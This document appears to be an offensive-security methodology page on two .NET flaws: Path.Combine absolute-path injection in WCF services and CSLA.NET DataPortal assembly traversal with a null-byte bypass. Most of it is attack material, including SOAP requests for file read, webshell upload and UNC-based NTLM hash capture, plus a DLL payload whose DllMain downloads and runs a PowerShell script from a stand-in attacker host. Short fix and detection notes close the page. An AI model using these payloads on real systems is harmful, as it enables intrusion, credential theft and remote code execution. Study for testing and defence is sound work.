# .NET Path Handling Vulnerabilities (Path.Combine Injection and Assembly Load Traversal)

## Overview

Two distinct .NET path-handling vuln classes → arbitrary file read/write or RCE:

**Variant 1 — Path.Combine() Absolute Path Injection:** `Path.Combine()` silently discards preceding components when any arg is absolute. User-controlled params without validation → attacker supplies absolute path, escapes intended dir. Enables file read, file write (RCE via webshell), SSRF via UNC. Common in WCF web services.

**Variant 2 — CSLA.NET DataPortal Assembly Traversal with Null-Byte Extension Bypass (CVE-2024-28698):** `/api/DataPortal` uses `MobileFormatter` binary protocol accepting assembly-qualified type names from client. Constructs path from client-supplied assembly name, calls `LoadFromAssemblyPath` without validation. Combined with file upload + null-byte extension truncation → RCE via attacker PE DLL (incl. files disguised as `.jpg`).

Both **P1 (Critical)**.

---

## Indicators of Vulnerability

```
# Variant 1 — Path.Combine injection in WCF services
- .svc endpoints accessible over HTTP/HTTPS
- WSDL available at ?wsdl or ?singleWsdl
- WCF-specific SOAP headers in responses
- ASP.NET / IIS response headers (X-Powered-By, Server: Microsoft-IIS)
- File-related operation names in WSDL: Download, Upload, Read, Write, Get, Store
- Decompiled source contains: Path.Combine(..., userControlledParam)

# Variant 2 — CSLA.NET DataPortal exposure
- Endpoint at /api/DataPortal
- Response header or body referencing Csla.Server.Hosts.DataPortalChannel
- Error messages containing: Could not load file or assembly 'C:\...\AppName\xxx.dll'
- Binary/octet-stream content type on DataPortal API responses
- Path traversal payloads in assembly name trigger filesystem error messages
```

---

## Variant 1: Path.Combine() Absolute Path Injection

```csharp
// Safe — relative input stays under intended base:
Path.Combine("C:\\app\\uploads\\", "report.pdf")
// Returns: C:\app\uploads\report.pdf

// Unsafe — absolute input silently discards the base:
Path.Combine("C:\\app\\uploads\\", "C:\\Windows\\win.ini")
// Returns: C:\Windows\win.ini

// UNC path enables SSRF / NTLM credential capture:
Path.Combine("C:\\app\\uploads\\", "\\\\attacker.com\\share\\file")
// Returns: \\attacker.com\share\file
```

### Discovery: Decompiling .NET Assemblies

**Step 1 — Enumerate IIS Application Mappings**
```
# C:\Windows\System32\inetsrv\config\applicationHost.config
# web.config in application roots
# <application path="/DataTransferServices" physicalPath="D:\app\services" />
```

**Step 2 — Locate Implementing Assembly**
```
# GET /DataTransferServices/CommonService.svc
# .svc reveals: Assembly="DataTransferServices", Service="DataTransferServices.CommonService"
```

**Step 3 — Enable WSDL Metadata (if disabled)**
```xml
<serviceMetadata httpGetEnabled="true" />
```

**Step 4 — Retrieve WSDL**
```
https://target/DataTransferServices/CommonService.svc?wsdl
https://target/DataTransferServices/CommonService.svc?singleWsdl
```

**Step 5 — Decompile Assembly**
```
# Tools: dnSpy, dotPeek, ILSpy, grepWin
# Search for: Path.Combine(  — where second+ arg traces back to SOAP/HTTP parameter
```

**Step 6 — Generate SOAP Requests from WSDL**
```
# 1. Parse WSDL: GET /DataTransferServices/CommonService.svc?wsdl
# 2. ID operation names, namespace URIs, parameter names
# 3. Construct SOAP envelope with correct SOAPAction header
# 4. Send to Caido Replay for manual testing
```

**Step 7 — Live Debugging with dnSpy**
```
# 1. Open target DLL in dnSpy
# 2. Debug → Attach to Process → select w3wp.exe
# 3. Architecture mismatch: IIS App Pool → Advanced Settings → Enable 32-Bit → use x86 dnSpy
# 4. Set breakpoint on Path.Combine() call site
# 5. If breakpoint hollow: Generate PDB with dotPeek → copy .pdb to assembly dir
# 6. Send test request, step through to confirm resolved path
```

### Exploitation

- **Arbitrary File Read:** absolute Windows path as filename param
- **Arbitrary File Write:** absolute path to web root + attacker content → webshell = RCE
- **SSRF / NTLM Capture:** UNC path to attacker host → Net-NTLMv2 hash via Responder

### Example Requests

**Arbitrary File Read:**
```http
POST /DataTransferServices/CommonService.svc HTTP/1.1
Host: target.example.com
Content-Type: text/xml; charset=utf-8
SOAPAction: "http://tempuri.org/ICommonService/DownloadFile"

<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/">
  <s:Body>
    <DownloadFile xmlns="http://tempuri.org/">
      <fileName>C:\Windows\win.ini</fileName>
    </DownloadFile>
  </s:Body>
</s:Envelope>
```

**Arbitrary File Write (Webshell → RCE):**
```http
POST /DataTransferServices/CommonService.svc HTTP/1.1
Host: target.example.com
Content-Type: text/xml; charset=utf-8
SOAPAction: "http://tempuri.org/ICommonService/UploadFile"

<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/">
  <s:Body>
    <UploadFile xmlns="http://tempuri.org/">
      <fileName>C:\inetpub\wwwroot\shell.aspx</fileName>
      <fileData>BASE64_ENCODED_WEBSHELL</fileData>
    </UploadFile>
  </s:Body>
</s:Envelope>
```

**UNC Path SSRF:**
```http
POST /DataTransferServices/CommonService.svc HTTP/1.1
Host: target.example.com
Content-Type: text/xml; charset=utf-8
SOAPAction: "http://tempuri.org/ICommonService/DownloadFile"

<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/">
  <s:Body>
    <DownloadFile xmlns="http://tempuri.org/">
      <fileName>\\attacker.example.com\share\trigger</fileName>
    </DownloadFile>
  </s:Body>
</s:Envelope>
```

---

## Variant 2: CSLA.NET DataPortal Assembly Traversal with Null-Byte Extension Bypass

CVE: **CVE-2024-28698**
Fixed: CSLA.NET 8.0 (April 2024)

```csharp
// Csla/Reflection/MethodCaller.cs — vulnerable path construction
string[] splitName = typeName.Split(',');

if (splitName.Length > 2)
{
    // splitName[1] = assembly name — fully user-controlled via binary protocol
    // No path traversal validation
    var asm = AssemblyLoadContext.Default.LoadFromAssemblyPath(
        AppContext.BaseDirectory + splitName[1].Trim() + ".dll"
    );
    return asm.GetType(splitName[0].Trim());
}
// Fixed in CSLA.NET 8.0: resolved path must start with AppContext.BaseDirectory
```

### Exploitation

**Step 1 — Confirm Path Traversal via Error Messages**

DataPortal fetch with traversal in assembly name → error reveals resolved path.

**Step 2 — Upload Malicious DLL**

```c
BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved) {
    if (reason == DLL_PROCESS_ATTACH) {
        system("powershell -c \"IEX(New-Object Net.WebClient).DownloadString('http://attacker.example.com/shell.ps1')\"");
    }
    return TRUE;
}
```

**Step 3 — Load DLL via DataPortal Assembly Traversal**

```
POST /api/DataPortal?operation=fetch
[MobileFormatter binary payload — assembly name: ..\..\upload_dir\shell]

# Resolves: AppContext.BaseDirectory + "..\..\upload_dir\shell" + ".dll"
# LoadFromAssemblyPath executes DllMain → RCE
```

**Step 4 — Null-Byte: Load Non-.dll Files**

```
Assembly name in binary payload: ..\..\uploads\shell.jpg\x00

# LoadFromAssemblyPath truncates at \x00 → loads shell.jpg (valid PE DLL) as assembly
```

PE DLL renamed `.jpg` (valid `MZ`/`4D5A` PE header) bypasses extension whitelist.

### Example Requests

**Confirming Path Traversal:**
```
POST /api/DataPortal?operation=fetch
Content-Type: application/octet-stream

[binary MobileFormatter payload — assembly name: BlazorExample.Shared\..\..\..\xxx]

# Expected error: Could not load file or assembly 'C:\inetpub\wwwroot\BlazorExample.Shared\..\..\..\xxx.dll'
```

**Loading Traversal DLL:**
```
POST /api/DataPortal?operation=fetch
Content-Type: application/octet-stream

[binary MobileFormatter payload — assembly name: ..\..\upload_dir\shell]
```

**Loading Non-.dll via Null-Byte:**
```
POST /api/DataPortal?operation=fetch
Content-Type: application/octet-stream

# Hex: [...] 2e 2e 5c 75 70 6c 6f 61 64 73 5c 73 68 65 6c 6c 2e 6a 70 67 00 [...]
#             .  .  \  u  p  l  o  a  d  s  \  s  h  e  l  l  .  j  p  g  ^null byte
```

**Impact Matrix:**

| Condition | Result |
|-----------|--------|
| File upload (`.dll` permitted) + CSLA DataPortal exposed | Full RCE |
| File upload (non-`.dll` only) + CSLA DataPortal exposed | RCE via null-byte truncation |
| No file upload but accessible network share | RCE via UNC + null byte |
| CSLA DataPortal exposed, no upload | Info disclosure (server paths via errors) |

---

## Validation

```bash
# Variant 1 — confirm arbitrary file read:
# Send SOAP with fileName = C:\Windows\win.ini
# Response should contain [fonts] section

# Variant 1 — confirm arbitrary file write:
# Write benign file to known web-accessible path
# Fetch over HTTP to confirm write succeeded

# Variant 1 — confirm UNC SSRF:
# Start Responder on attacker host
# Send SOAP with fileName = \\<attacker-ip>\share\x
# Observe inbound SMB + Net-NTLMv2 hash

# Variant 2 — confirm path traversal:
# Send DataPortal with traversal assembly name (e.g., ..\xxx)
# Error reveals AppContext.BaseDirectory + confirms traversal depth

# Variant 2 — confirm RCE:
# Upload DLL payload (or PE DLL with safe extension + null-byte)
# Trigger load via DataPortal
# Observe DNS/HTTP callback to attacker infrastructure
```

---

## Key Takeaways

- **Path.Combine() is not security boundary.** Absolute path arg (drive letter, UNC `\\`, root sep) silently discards preceding components. Validate user paths are relative before passing.
- **WCF/SOAP services = high-value white-box target.** WSDL exposes ops; dnSpy + dotPeek for live IIS debugging.
- **CSLA.NET MobileFormatter = uncommon but exploitable.** `/api/DataPortal` ID via errors and headers.
- **Null-byte extension truncation persists in modern .NET.** `LoadFromAssemblyPath` terminates at null bytes → bypass extension whitelist. Any uploaded file with valid PE header (`MZ`/`4D5A`) = loadable.
- **Variant 1 fix:** Validate input doesn't start with drive letter, UNC `\\`, or path separator before `Path.Combine()`.
- **Variant 2 fix (CVE-2024-28698):** Upgrade CSLA.NET 8.0+.
- **Detection signals:**
 - Requests to `.svc` with absolute path strings (`C:\`, `\\`, `/etc/`)
 - Requests to `/api/DataPortal` with `..` or `\` in binary payload
 - `LoadFromAssemblyPath` resolving outside app dir
 - Outbound SMB from `w3wp.exe` to external hosts
 - PE DLL magic (`MZ`/`4D5A`) in uploads with non-executable extensions
